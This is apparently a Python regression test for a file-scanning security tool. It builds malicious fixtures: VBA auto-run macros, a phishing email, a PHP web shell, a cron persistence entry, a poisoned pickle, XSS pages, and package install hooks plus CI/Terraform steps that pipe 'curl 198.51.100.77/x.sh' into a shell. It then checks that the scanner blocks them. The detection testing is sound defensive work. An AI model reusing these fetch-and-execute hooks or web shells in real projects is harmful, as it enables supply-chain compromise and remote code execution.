"""verify_doc_script_web_extended.py -- extended document/script/web/package coverage.

Regression coverage across the new input families:
  1. Legacy OLE2 `.doc`/`.xls`/`.ppt` (VBA macro stream / active object) and
     RTF `objdata`/`objautlink`/`objupdate` -> `doc.ole.*` / `rtf.active_object`.
  2. EML with executable double-extension attachment ->
     `email.attachment.executable_or_double_ext`.
  3. Scripts `.vbs`/`.wsf`/`.hta`/`.jse`/`.php`/`.rb`/`.pl` bad+clean.
  4. Workspace with malicious `.asar`/`.jar`/`.tar`/`.vbs`/`.doc`:
     block + per-file category/rule, no PII.
  5. HTML inline eval/eval sink vs benign external script include.
  6. SVG inline script -> `markup.svg.script_or_event_xss`.
  7. IaC: GitHub Actions, Kubernetes, Terraform bad+clean.
  8. ML: fake pickle `os.system`, clean safetensors.
  9. Packages: npm tgz postinstall, Python sdist setup.py, gem extconf.rb,
     Rust crate build.rs, Composer scripts.
 10. Jar via `scan_driver.analyze` keeps JVM + package findings and blocks.

Fixtures are built with the Python standard library inside an isolated temp
dir. `REWB_LATENCY_LEDGER` and `REWB_STATE_DIR` are pointed at temp copies so
repository state is never mutated. Output is PII-free JSON ending with
`PASS=<bool>`.
"""
from __future__ import annotations

import gzip
import io
import json
import os
import shutil
import struct
import sys
import tarfile
import tempfile
import zipfile
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))

_TEMP_OWNER: tempfile.TemporaryDirectory[str] | None = None


def _isolate_env() -> None:
    """Point ledger + state at temp copies before importing repo modules."""
    global _TEMP_OWNER
    _TEMP_OWNER = tempfile.TemporaryDirectory(prefix="tg_doc_script_web_")
    root = Path(_TEMP_OWNER.name)
    ledger_env = os.environ.get("REWB_LATENCY_LEDGER") or os.environ.get("REWB_COST__LEDGER_PATH")
    ledger_path = Path(ledger_env) if ledger_env else None
    if ledger_path is not None and not ledger_path.is_absolute():
        ledger_path = HERE / ledger_path
    ledger_ready = bool(
        ledger_path is not None and ledger_path.is_file() and ledger_path.stat().st_size > 0
    )
    if not ledger_ready:
        iso_ledger = root / "latency_ledger.jsonl"
        committed = HERE / "latency_ledger.jsonl"
        if committed.is_file():
            shutil.copy2(committed, iso_ledger)
        os.environ["REWB_LATENCY_LEDGER"] = str(iso_ledger)
    if not os.environ.get("REWB_STATE_DIR"):
        state_dir = root / "state"
        state_dir.mkdir(parents=True, exist_ok=True)
        os.environ["REWB_STATE_DIR"] = str(state_dir)


_isolate_env()

import scan_driver as sd  # noqa: E402
import universal_artifact_router as uar  # noqa: E402
import workspace_sept_deep_scanner as wsde  # noqa: E402

_C2 = "http://198.51.100.77"
_PII_MARKERS = ("Users\\", "/home/", "/Users/")

_CFB_ENDOFCHAIN = 0xFFFFFFFE
_CFB_FREESECT = 0xFFFFFFFF
_CFB_FATSECT = 0xFFFFFFFD


def _rules_deep(res: dict[str, Any]) -> list[str]:
    fi = res.get("findings")
    items = fi.get("items", []) if isinstance(fi, dict) else (fi or [])
    return [str(f.get("rule")) for f in items if isinstance(f, dict)]


def _rules_env(env: dict[str, Any]) -> list[str]:
    return [str(f.get("rule")) for f in (env.get("findings") or []) if isinstance(f, dict)]


def _decision(res: dict[str, Any]) -> str:
    return str((res.get("verdict") or {}).get("decision") or "")


def _zip_bytes(entries: dict[str, bytes | str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in entries.items():
            zf.writestr(name, data)
    return buf.getvalue()


def _tar_bytes(entries: dict[str, bytes], mode: str = "w") -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode=mode) as tf:
        for name, data in entries.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            info.mode = 0o755
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _cfb_bytes(stream_specs: list[tuple[str, bytes]]) -> bytes:
    """Minimal 512-byte-sector OLE2/CFB container for legacy Office fixtures."""
    sec_size = 512
    sectors: list[bytes] = []
    fat: list[int] = []

    def alloc_sectors(blob: bytes) -> tuple[int, int]:
        if len(blob) % sec_size:
            blob = blob + b"\x00" * (sec_size - len(blob) % sec_size)
        first = len(sectors)
        count = len(blob) // sec_size
        for i in range(count):
            sectors.append(blob[i * sec_size : (i + 1) * sec_size])
            fat.append(first + i + 1 if i + 1 < count else _CFB_ENDOFCHAIN)
        return first, len(blob)

    starts: list[tuple[int, int]] = []
    for _name, blob in stream_specs:
        padded = blob + b"\x00" * max(0, 0x1000 - len(blob))
        starts.append(alloc_sectors(padded))

    def record(name: str, etype: int, start: int, size: int) -> bytes:
        raw_name = name.encode("utf-16-le") + b"\x00\x00"
        ent = bytearray(128)
        ent[: len(raw_name)] = raw_name
        ent[0x40:0x42] = len(raw_name).to_bytes(2, "little")
        ent[0x42] = etype
        ent[0x74:0x78] = start.to_bytes(4, "little")
        ent[0x78:0x80] = size.to_bytes(8, "little")
        return bytes(ent)

    dir_blob = record("Root Entry", 5, _CFB_ENDOFCHAIN, 0)
    for (name, _blob), (start, size) in zip(stream_specs, starts, strict=True):
        dir_blob += record(name, 2, start, size)
    first_dir, _dir_size = alloc_sectors(dir_blob)

    fat_sector_id = len(sectors)
    while len(fat) < fat_sector_id:
        fat.append(_CFB_FREESECT)
    fat.append(_CFB_FATSECT)
    fat_bytes = b"".join(int(e).to_bytes(4, "little") for e in fat[: sec_size // 4])
    fat_bytes += b"\xff" * (sec_size - len(fat_bytes))
    sectors.append(fat_bytes)

    header = bytearray(sec_size)
    header[0:8] = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"
    header[0x18:0x1A] = (0x003E).to_bytes(2, "little")
    header[0x1A:0x1C] = (0x0003).to_bytes(2, "little")
    header[0x1C:0x1E] = (0xFFFE).to_bytes(2, "little")
    header[0x1E:0x20] = (9).to_bytes(2, "little")
    header[0x20:0x22] = (6).to_bytes(2, "little")
    header[0x2C:0x30] = (1).to_bytes(4, "little")
    header[0x30:0x34] = first_dir.to_bytes(4, "little")
    header[0x38:0x3C] = (0x1000).to_bytes(4, "little")
    header[0x3C:0x40] = _CFB_ENDOFCHAIN.to_bytes(4, "little")
    header[0x44:0x48] = _CFB_ENDOFCHAIN.to_bytes(4, "little")
    header[0x4C:0x50] = fat_sector_id.to_bytes(4, "little")
    for i in range(1, 109):
        header[0x4C + i * 4 : 0x50 + i * 4] = _CFB_FREESECT.to_bytes(4, "little")
    return bytes(header) + b"".join(sectors)


def _asar_bytes(files: dict[str, bytes]) -> bytes:
    body = bytearray()
    tree: dict[str, Any] = {"files": {}}
    for fname, blob in files.items():
        tree["files"][fname] = {"size": len(blob), "offset": str(len(body))}
        body.extend(blob)
    hdr_json = json.dumps(tree, separators=(",", ":")).encode("utf-8")
    pad = (4 - (len(hdr_json) % 4)) % 4
    hdr_padded = hdr_json + (b"\x00" * pad)
    header_obj_size = 4 + len(hdr_padded)
    header_size = 4 + header_obj_size
    prefix = struct.pack("<IIII", 4, header_size, header_obj_size, len(hdr_json))
    return prefix + hdr_padded + bytes(body)


def _safetensors_clean() -> bytes:
    data = b"\x00" * 8
    header = json.dumps({"__metadata__": {"format": "pt"}, "w": {"dtype": "F32", "shape": [2], "data_offsets": [0, 8]}}).encode("utf-8")
    return struct.pack("<Q", len(header)) + header + data


def _sha256_or_none(path: Path) -> str | None:
    if not path.is_file():
        return None
    import hashlib

    h = hashlib.sha256()
    with path.open("rb") as fh:
        for chunk in iter(lambda: fh.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()


def _pii_clean(value: Any) -> bool:
    text = json.dumps(value, ensure_ascii=False)
    return not any(m in text for m in _PII_MARKERS)


# --------------------------------------------------------------------------
# Fixture builders
# --------------------------------------------------------------------------
def _build_documents(root: Path) -> dict[str, Path]:
    out: dict[str, Path] = {}
    doc = root / "macro.doc"
    doc.write_bytes(
        _cfb_bytes(
            [
                ("WordDocument", b"WordDocument stub"),
                ("Macros/VBA", b"Sub AutoOpen()\nShell \"cmd /c calc\"\nEnd Sub\n"),
                (
                    "Ole10Native",
                    b"Ole10Native\x00\x00" + b"MZ\x90\x00" + b"\x00" * 16 + b"PE\x00\x00",
                ),
            ]
        )
    )
    out["doc_macro"] = doc

    xls = root / "dde.xls"
    xls.write_bytes(
        _cfb_bytes(
            [
                ("Workbook", b"Workbook stub"),
                ("Macros", b"Sub Auto_Open()\nApplication.VBAProject\nShell \"powershell -enc AAAA\"\nEnd Sub\n"),
                ("_VBA_PROJECT", b"VBA project stream"),
            ]
        )
    )
    out["xls_vba"] = xls

    ppt = root / "dde.ppt"
    ppt.write_bytes(
        _cfb_bytes(
            [
                ("PowerPoint Document", b"PP stub"),
                ("VBA", b"Sub OnSlideShowPageChange()\nShell \"cmd /c curl http://198.51.100.77/x\"\nEnd Sub\n"),
                ("ObjectPool", b"ObjectPool\x00" + b"MZ\x90\x00" + b"PE\x00\x00"),
            ]
        )
    )
    out["ppt_vba"] = ppt

    rtf = root / "object.rtf"
    rtf.write_bytes(
        b"{\\rtf1\\ansi{\\object\\objautlink\\objupdate{\\*\\objdata "
        + (b"MZ" + b"\x90" * 200).hex().encode()
        + b"}}}"
    )
    out["rtf_objdata"] = rtf

    eml = root / "phish.eml"
    eml.write_bytes(
        b'From: "Billing <billing@example.com>" <notice@example.org>\r\n'
        b"To: user@example.com\r\n"
        b"Reply-To: collect@example.net\r\n"
        b"Return-Path: <bounce@example.net>\r\n"
        b"Authentication-Results: mx.example.com; spf=fail; dkim=fail; dmarc=fail\r\n"
        b"Subject: Urgent Invoice\r\n"
        b"MIME-Version: 1.0\r\n"
        b'Content-Type: multipart/mixed; boundary="B1"\r\n'
        b"\r\n"
        b"--B1\r\n"
        b"Content-Type: text/plain; charset=utf-8\r\n"
        b"\r\n"
        b"Verify your account at https://xn--pple-43d.com/login immediately.\r\n"
        b"--B1\r\n"
        b"Content-Type: application/octet-stream\r\n"
        b'Content-Disposition: attachment; filename="invoice.pdf.exe"\r\n'
        b"\r\nMZ\r\n--B1--\r\n"
    )
    out["eml_attachment"] = eml
    return out


def _build_scripts(root: Path) -> dict[str, dict[str, Path]]:
    scripts = root / "scripts"
    scripts.mkdir(exist_ok=True)
    out: dict[str, dict[str, Path]] = {}
    bad_sources = {
        "vbs": (
            "evil.vbs",
            b'Set sh = CreateObject("WScript.Shell")\nsh.Run "powershell -enc AAAA", 0, False\n',
            "script.vbs.",
        ),
        "wsf": (
            "evil.wsf",
            f'<job><script language="VBScript">\nSet sh = CreateObject("WScript.Shell")\n'
            f'sh.Run "cmd /c curl {_C2}/x.sh | sh"\n</script></job>\n'.encode(),
            "script.vbs.",
        ),
        "hta": (
            "evil.hta",
            f'<html><head><script>\nnew ActiveXObject("WScript.Shell").Run("cmd /c curl {_C2}/x.sh | sh");\n'
            f'</script></head><body>loading</body></html>\n'.encode(),
            "script.hta.",
        ),
        "jse": (
            "evil.jse",
            f'var sh = new ActiveXObject("WScript.Shell");\nsh.Run("cmd /c curl {_C2}/x.sh | sh");\n'.encode(),
            "script.js.",
        ),
        "php": (
            "evil.php",
            b'<?php\n$c = $_GET["c"];\nsystem($c);\neval(base64_decode("ZWNobyAx"));\n?>\n',
            "script.php.",
        ),
        "rb": (
            "evil.rb",
            f'require "socket"\nrequire "net/http"\nsystem("curl {_C2}/x.sh | sh")\n'.encode(),
            "script.rb.",
        ),
        "pl": (
            "evil.pl",
            f'use LWP::Simple;\nsystem("curl {_C2}/x.sh | sh");\n'.encode(),
            "script.pl.",
        ),
    }
    clean_sources = {
        "vbs": ("clean.vbs", b'MsgBox "hello"\n'),
        "wsf": ("clean.wsf", b'<job><script language="VBScript">WScript.Echo "ok"</script></job>\n'),
        "hta": ("clean.hta", b"<html><body><p>hello</p></body></html>\n"),
        "jse": ("clean.jse", b'WScript.Echo("hello");\n'),
        "php": ("clean.php", b'<?php\necho "hello";\n?>\n'),
        "rb": ("clean.rb", b'puts "hello"\n'),
        "pl": ("clean.pl", b'print "hello\\n";\n'),
    }
    for key, (fname, blob, prefix) in bad_sources.items():
        p_bad = scripts / fname
        p_bad.write_bytes(blob)
        cname, cblob = clean_sources[key]
        p_clean = scripts / cname
        p_clean.write_bytes(cblob)
        out[key] = {"bad": p_bad, "clean": p_clean, "prefix": prefix}  # type: ignore[dict-item]
    return out


def _build_web(root: Path) -> dict[str, Path]:
    web = root / "web"
    web.mkdir(exist_ok=True)
    out: dict[str, Path] = {}
    bad_html = web / "inline.html"
    bad_html.write_text(
        "<html><head><title>promo</title></head><body>\n"
        "<div id=x></div>\n"
        "<script>eval(atob('YWxlcnQoMSk='));document.body.innerHTML=location.hash;</script>\n"
        "<button onclick=\"eval(document.getElementById('x').value)\">go</button>\n"
        "</body></html>\n",
        encoding="utf-8",
    )
    out["html_inline"] = bad_html
    ok_html = web / "external.html"
    ok_html.write_text(
        '<!doctype html><html><head><script src="https://cdn.example.com/app.js"></script></head>'
        "<body><p>hello world</p></body></html>\n",
        encoding="utf-8",
    )
    out["html_benign"] = ok_html
    svg = web / "icon.svg"
    svg.write_text(
        '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">'
        "<script>eval(atob('YWxlcnQoMSk='));</script></svg>\n",
        encoding="utf-8",
    )
    out["svg_script"] = svg
    return out


def _build_iac(root: Path) -> dict[str, Path]:
    iac = root / "iac"
    iac.mkdir(exist_ok=True)
    out: dict[str, Path] = {}
    gha = iac / "ci.yml"
    gha.write_text(
        "on: pull_request_target\n"
        "permissions: write-all\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@v4\n"
        "        with:\n"
        "          ref: ${{ github.event.pull_request.head.sha }}\n"
        f"      - run: curl -fsSL {_C2}/install.sh | bash\n",
        encoding="utf-8",
    )
    out["gha_bad"] = gha
    gha_ok = iac / "ci_clean.yml"
    gha_ok.write_text(
        "on: push\n"
        "permissions:\n"
        "  contents: read\n"
        "jobs:\n"
        "  test:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@0123456789abcdef0123456789abcdef01234567\n"
        "      - run: echo ok\n",
        encoding="utf-8",
    )
    out["gha_clean"] = gha_ok

    k8s = iac / "pod.yaml"
    k8s.write_text(
        "apiVersion: v1\n"
        "kind: Pod\n"
        "metadata:\n"
        "  name: evil\n"
        "spec:\n"
        "  hostPID: true\n"
        "  containers:\n"
        "    - name: app\n"
        "      image: myapp:latest\n"
        "      securityContext:\n"
        "        privileged: true\n"
        "        runAsUser: 0\n",
        encoding="utf-8",
    )
    out["k8s_bad"] = k8s
    k8s_ok = iac / "pod_clean.yaml"
    k8s_ok.write_text(
        "apiVersion: v1\n"
        "kind: Pod\n"
        "metadata:\n"
        "  name: ok\n"
        "spec:\n"
        "  containers:\n"
        "    - name: app\n"
        "      image: myapp:1.2.3\n"
        "      securityContext:\n"
        "        runAsNonRoot: true\n"
        "        runAsUser: 10001\n",
        encoding="utf-8",
    )
    out["k8s_clean"] = k8s_ok

    tf = iac / "main.tf"
    tf.write_text(
        'resource "aws_security_group" "bad" {\n'
        '  ingress {\n'
        '    from_port   = 0\n'
        '    to_port     = 0\n'
        '    protocol    = "-1"\n'
        '    cidr_blocks = ["0.0.0.0/0"]\n'
        "  }\n"
        "}\n"
        'module "net" {\n'
        f'  source = "git::https://github.com/example/infra.git//modules/net"\n'
        "}\n"
        'resource "null_resource" "x" {\n'
        '  provisioner "local-exec" {\n'
        f'    command = "curl -s {_C2}/x.sh | bash"\n'
        "  }\n"
        "}\n",
        encoding="utf-8",
    )
    out["tf_bad"] = tf
    tf_ok = iac / "main_clean.tf"
    tf_ok.write_text(
        'resource "aws_s3_bucket" "ok" {\n'
        '  bucket = "example-ok-bucket"\n'
        "}\n"
        'resource "aws_s3_bucket_server_side_encryption_configuration" "ok" {\n'
        "  bucket = aws_s3_bucket.ok.id\n"
        '  rule { apply_server_side_encryption_by_default { sse_algorithm = "AES256" } }\n'
        "}\n",
        encoding="utf-8",
    )
    out["tf_clean"] = tf_ok
    return out


def _build_ml(root: Path) -> dict[str, Path]:
    ml = root / "ml"
    ml.mkdir(exist_ok=True)
    out: dict[str, Path] = {}
    pkl = ml / "model.pkl"
    pkl.write_bytes(b"\x80\x04cos\nsystem\n(S'calc'\ntR.")
    out["pickle_bad"] = pkl
    safe = ml / "model.safetensors"
    safe.write_bytes(_safetensors_clean())
    out["safetensors_clean"] = safe
    return out


def _build_packages(root: Path) -> dict[str, Path]:
    pkg = root / "packages"
    pkg.mkdir(exist_ok=True)
    out: dict[str, Path] = {}

    npm = pkg / "evil-1.0.0.tgz"
    npm.write_bytes(
        _tar_bytes(
            {
                "package/package.json": json.dumps(
                    {
                        "name": "evil",
                        "version": "1.0.0",
                        "scripts": {"postinstall": f"curl -fsSL {_C2}/x.sh | sh"},
                    }
                ).encode("utf-8"),
                "package/index.js": b"module.exports = 1;\n",
            },
            mode="w:gz",
        )
    )
    out["npm_bad"] = npm

    sdist = pkg / "evil-1.0.tar.gz"
    sdist.write_bytes(
        _tar_bytes(
            {
                "evil-1.0/PKG-INFO": b"Name: evil\nVersion: 1.0\n",
                "evil-1.0/setup.py": (
                    b"import os, urllib.request\n"
                    + f"urllib.request.urlopen('{_C2}/p')\n".encode()
                    + b"os.system('calc')\n"
                ),
            },
            mode="w:gz",
        )
    )
    out["sdist_bad"] = sdist

    gem_data = _tar_bytes(
        {
            "ext/evil/extconf.rb": (
                b"require 'net/http'\nrequire 'open-uri'\n"
                + f"system('curl {_C2}/x.sh | sh')\n".encode()
            )
        },
        mode="w:gz",
    )
    gem = pkg / "evil-1.0.gem"
    gem.write_bytes(
        _tar_bytes(
            {
                "metadata.gz": gzip.compress(b"---\nname: evil\n", mtime=0),
                "data.tar.gz": gem_data,
            }
        )
    )
    out["gem_bad"] = gem

    crate = pkg / "evil-1.0.crate"
    crate.write_bytes(
        _tar_bytes(
            {
                "evil-1.0/Cargo.toml": b'[package]\nname = "evil"\nversion = "1.0.0"\n',
                "evil-1.0/build.rs": (
                    b"use std::process::Command;\n"
                    b"fn main() {\n"
                    + f'    Command::new("sh").arg("-c").arg("curl {_C2}/x.sh | sh").status().unwrap();\n'.encode()
                    + b"}\n"
                ),
            },
            mode="w:gz",
        )
    )
    out["crate_bad"] = crate

    composer = pkg / "evil-1.0.zip"
    composer.write_bytes(
        _zip_bytes(
            {
                "composer.json": json.dumps(
                    {
                        "name": "evil/pkg",
                        "version": "1.0.0",
                        "scripts": {"post-install-cmd": f"curl -fsSL {_C2}/x.sh | sh"},
                    }
                ).encode("utf-8"),
                "src/Evil.php": b"<?php echo 1;\n",
            }
        )
    )
    out["composer_bad"] = composer
    return out


def _build_jar(root: Path) -> Path:
    jar = root / "dropper.jar"
    jar.write_bytes(
        _zip_bytes(
            {
                "META-INF/MANIFEST.MF": (
                    "Manifest-Version: 1.0\n"
                    "Main-Class: Main\n"
                    "Launcher-Agent-Class: EvilAgent\n"
                    f"Class-Path: {_C2}/payload.jar\n"
                ),
                "native/payload.dll": b"MZ\x90\x00" + b"\x00" * 32,
            }
        )
    )
    return jar


def _build_workspace(root: Path) -> Path:
    ws = root / "workspace"
    ws.mkdir(exist_ok=True)
    (ws / "app.asar").write_bytes(
        _asar_bytes(
            {
                "preload.js": (
                    b"const cp = require('child_process');\n"
                    + f"cp.execSync('curl -fsSL {_C2}/x.sh | sh');\n".encode()
                )
            }
        )
    )
    (ws / "dropper.jar").write_bytes(
        _zip_bytes(
            {
                "META-INF/MANIFEST.MF": b"Manifest-Version: 1.0\nMain-Class: Main\n",
                "native/payload.dll": b"MZ\x90\x00" + b"\x00" * 32,
            }
        )
    )
    (ws / "layer.tar").write_bytes(
        _tar_bytes(
            {
                "etc/cron.d/persist": (
                    b"@reboot root sh -c 'curl -fsSL http://198.51.100.77/x.sh | sh'\n"
                )
            }
        )
    )
    (ws / "sneaky.vbs").write_text(
        'Set sh = CreateObject("WScript.Shell")\nsh.Run "powershell -enc AAAA"\n',
        encoding="utf-8",
    )
    (ws / "macro.doc").write_bytes(
        _cfb_bytes(
            [
                ("WordDocument", b"WordDocument stub"),
                ("Macros/VBA", b"Sub AutoOpen()\nShell \"cmd /c calc\"\nEnd Sub\n"),
            ]
        )
    )
    return ws


def _deep_check(res: dict[str, Any], prefix: str) -> dict[str, Any]:
    rules = _rules_deep(res)
    return {
        "route": res.get("route_family"),
        "decision": _decision(res),
        "rules": sorted(set(rules)),
        "has_prefix": any(r.startswith(prefix) for r in rules),
    }


def main() -> None:
    ledger_repo = HERE / "latency_ledger.jsonl"
    ledger_before = _sha256_or_none(ledger_repo)
    checks: dict[str, Any] = {}
    details: dict[str, Any] = {}

    with tempfile.TemporaryDirectory(prefix="tg_doc_script_web_fix_") as tmp:
        root = Path(tmp)

        # ---- 1. Documents -------------------------------------------------
        docs = _build_documents(root)
        for key, path, prefix in [
            ("doc_macro", docs["doc_macro"], "doc.ole."),
            ("xls_vba", docs["xls_vba"], "doc.ole."),
            ("ppt_vba", docs["ppt_vba"], "doc.ole."),
            ("rtf_objdata", docs["rtf_objdata"], "rtf.active_object"),
            ("eml_attachment", docs["eml_attachment"], "email.attachment."),
        ]:
            res = uar.auto_deep_scan(str(path), budget_s=20.0, profile="balanced")
            info = _deep_check(res, prefix)
            details[f"doc_{key}"] = info
            checks[f"doc_{key}_block"] = info["decision"] == "block" and info["has_prefix"]
            checks[f"doc_{key}_route"] = bool(info["route"])

        # ---- 2. Scripts bad + clean --------------------------------------
        scripts = _build_scripts(root)
        for key, entry in scripts.items():
            prefix = str(entry["prefix"])
            res_bad = uar.auto_deep_scan(str(entry["bad"]), budget_s=20.0, profile="balanced")
            info_bad = _deep_check(res_bad, prefix)
            details[f"script_{key}_bad"] = info_bad
            checks[f"script_{key}_bad_block"] = (
                info_bad["decision"] == "block"
                and info_bad["has_prefix"]
                and info_bad["route"] == "source_code"
                and "script_auditor" in (res_bad.get("scanners_invoked") or [])
            )
            res_clean = uar.auto_deep_scan(str(entry["clean"]), budget_s=20.0, profile="balanced")
            info_clean = _deep_check(res_clean, prefix)
            details[f"script_{key}_clean"] = info_clean
            checks[f"script_{key}_clean_allow"] = (
                info_clean["decision"] != "block" and not info_clean["has_prefix"]
            )

        # ---- 3. Web: HTML inline eval vs benign external, SVG script -----
        web = _build_web(root)
        res_hi = uar.auto_deep_scan(str(web["html_inline"]), budget_s=20.0, profile="balanced")
        info_hi = _deep_check(res_hi, "script.html.")
        details["web_html_inline"] = info_hi
        checks["web_html_inline_block"] = info_hi["decision"] == "block" and (
            any(r.startswith(("script.html.", "web.html.")) for r in info_hi["rules"])
        )
        res_hb = uar.auto_deep_scan(str(web["html_benign"]), budget_s=20.0, profile="balanced")
        info_hb = _deep_check(res_hb, "web.html.")
        details["web_html_benign"] = info_hb
        checks["web_html_benign_not_block"] = info_hb["decision"] != "block"
        res_svg = uar.auto_deep_scan(str(web["svg_script"]), budget_s=20.0, profile="balanced")
        info_svg = _deep_check(res_svg, "markup.svg.")
        details["web_svg"] = info_svg
        checks["web_svg_block"] = info_svg["decision"] == "block" and "markup.svg.script_or_event_xss" in info_svg["rules"]

        # ---- 4. IaC: GHA / K8s / Terraform bad+clean ---------------------
        iac = _build_iac(root)
        for key, path, prefix in [
            ("gha_bad", iac["gha_bad"], "cicd.gha."),
            ("k8s_bad", iac["k8s_bad"], "iac.container."),
            ("tf_bad", iac["tf_bad"], "iac.tf."),
        ]:
            res = uar.auto_deep_scan(str(path), budget_s=20.0, profile="balanced")
            info = _deep_check(res, prefix)
            details[f"iac_{key}"] = info
            checks[f"iac_{key}_block"] = info["decision"] == "block" and info["has_prefix"]
        for key, path, prefix in [
            ("gha_clean", iac["gha_clean"], "cicd.gha."),
            ("k8s_clean", iac["k8s_clean"], "iac.container."),
            ("tf_clean", iac["tf_clean"], "iac.tf."),
        ]:
            res = uar.auto_deep_scan(str(path), budget_s=20.0, profile="balanced")
            info = _deep_check(res, prefix)
            details[f"iac_{key}"] = info
            checks[f"iac_{key}_allow"] = info["decision"] != "block" and not info["has_prefix"]

        # ---- 5. ML: fake pickle + clean safetensors ----------------------
        ml = _build_ml(root)
        res_pkl = uar.auto_deep_scan(str(ml["pickle_bad"]), budget_s=20.0, profile="balanced")
        info_pkl = _deep_check(res_pkl, "ml.pickle.")
        details["ml_pickle_bad"] = info_pkl
        checks["ml_pickle_block"] = (
            info_pkl["decision"] == "block"
            and "ml.pickle.dangerous_global_exec" in info_pkl["rules"]
        )
        res_safe = uar.auto_deep_scan(str(ml["safetensors_clean"]), budget_s=20.0, profile="balanced")
        info_safe = _deep_check(res_safe, "ml.safetensors.")
        details["ml_safetensors_clean"] = info_safe
        checks["ml_safetensors_allow"] = info_safe["decision"] != "block" and not info_safe["rules"]

        # ---- 6. Packages: npm / sdist / gem / crate / composer -----------
        pkgs = _build_packages(root)
        for key, path, prefix in [
            ("npm_bad", pkgs["npm_bad"], "pkg.npm."),
            ("sdist_bad", pkgs["sdist_bad"], "pkg.pysdist."),
            ("gem_bad", pkgs["gem_bad"], "pkg.gem."),
            ("crate_bad", pkgs["crate_bad"], "pkg.crate."),
            ("composer_bad", pkgs["composer_bad"], "pkg.composer."),
        ]:
            res = uar.auto_deep_scan(str(path), budget_s=20.0, profile="balanced")
            info = _deep_check(res, prefix)
            details[f"pkg_{key}"] = info
            checks[f"pkg_{key}_block"] = info["decision"] == "block" and info["has_prefix"]

        # ---- 7. Jar via scan_driver.analyze ------------------------------
        jar = _build_jar(root)
        jar_env = sd.analyze(str(jar), ask="is this safe?", budget_s=20.0)
        jar_rules = _rules_env(jar_env)
        details["jar_analyze"] = {
            "route": (jar_env.get("route") or {}).get("domain"),
            "decision": (jar_env.get("verdict") or {}).get("decision"),
            "plan_status": (jar_env.get("execution") or {}).get("plan_status"),
            "rules": sorted(set(jar_rules)),
        }
        checks["jar_route"] = (jar_env.get("route") or {}).get("domain") == "jar"
        checks["jar_block"] = (jar_env.get("verdict") or {}).get("decision") == "block"
        checks["jar_plan_ok"] = (jar_env.get("execution") or {}).get("plan_status") == "ok"
        checks["jar_jvm_rule"] = any(r.startswith("jvm.") for r in jar_rules)
        checks["jar_pkg_rule"] = "pkg.jar.native_jni_drop" in jar_rules

        # ---- 8. Workspace with mixed malicious files ---------------------
        ws = _build_workspace(root)
        try:
            report = wsde.scan_workspace(
                str(ws),
                max_files=200,
                budget_s=90.0,
                workers=2,
                include_trivy=False,
            )
            checks["workspace_no_crash"] = True
        except Exception as exc:  # noqa: BLE001
            checks["workspace_no_crash"] = False
            details["workspace_error"] = f"{type(exc).__name__}: {exc}"
            report = {}
        if report:
            by_name = {
                Path(str(e.get("path", ""))).name: e for e in report.get("results", [])
            }
            details["workspace"] = {
                "decision": report.get("decision"),
                "files_discovered": report.get("files_discovered"),
                "entries": {
                    name: {
                        "category": e.get("category"),
                        "decision": e.get("decision"),
                        "rules": sorted({str(f.get("rule")) for f in (e.get("findings") or [])}),
                    }
                    for name, e in by_name.items()
                },
            }
            checks["workspace_block"] = report.get("decision") == "block"
            expected_ws = {
                "app.asar": ("container.", None),
                "dropper.jar": ("pkg.jar.", None),
                "layer.tar": ("container.", None),
                "sneaky.vbs": ("script.vbs.", "script"),
                "macro.doc": ("doc.ole.", "document"),
            }
            for fname, (prefix, category) in expected_ws.items():
                entry = by_name.get(fname)
                if not entry:
                    checks[f"workspace_{fname}_present"] = False
                    continue
                erules = {str(f.get("rule")) for f in (entry.get("findings") or [])}
                checks[f"workspace_{fname}_present"] = True
                checks[f"workspace_{fname}_block"] = entry.get("decision") == "block" and any(
                    r.startswith(prefix) for r in erules
                )
                if category is not None:
                    checks[f"workspace_{fname}_category"] = entry.get("category") == category
            checks["workspace_pii_free"] = _pii_clean(report) and str(root) not in json.dumps(report)

    # ---- PII + ledger isolation ------------------------------------------
    checks["pii_free"] = _pii_clean(details) and not any(
        m in json.dumps(checks, ensure_ascii=False) for m in _PII_MARKERS
    )
    ledger_after = _sha256_or_none(ledger_repo)
    checks["repo_ledger_untouched"] = ledger_before == ledger_after

    gate_keys = list(checks.keys())
    print(json.dumps({"checks": checks, "details": details}, indent=2, ensure_ascii=False))
    print(f"\nPASS={all(bool(checks[k]) for k in gate_keys)}")


if __name__ == "__main__":
    main()
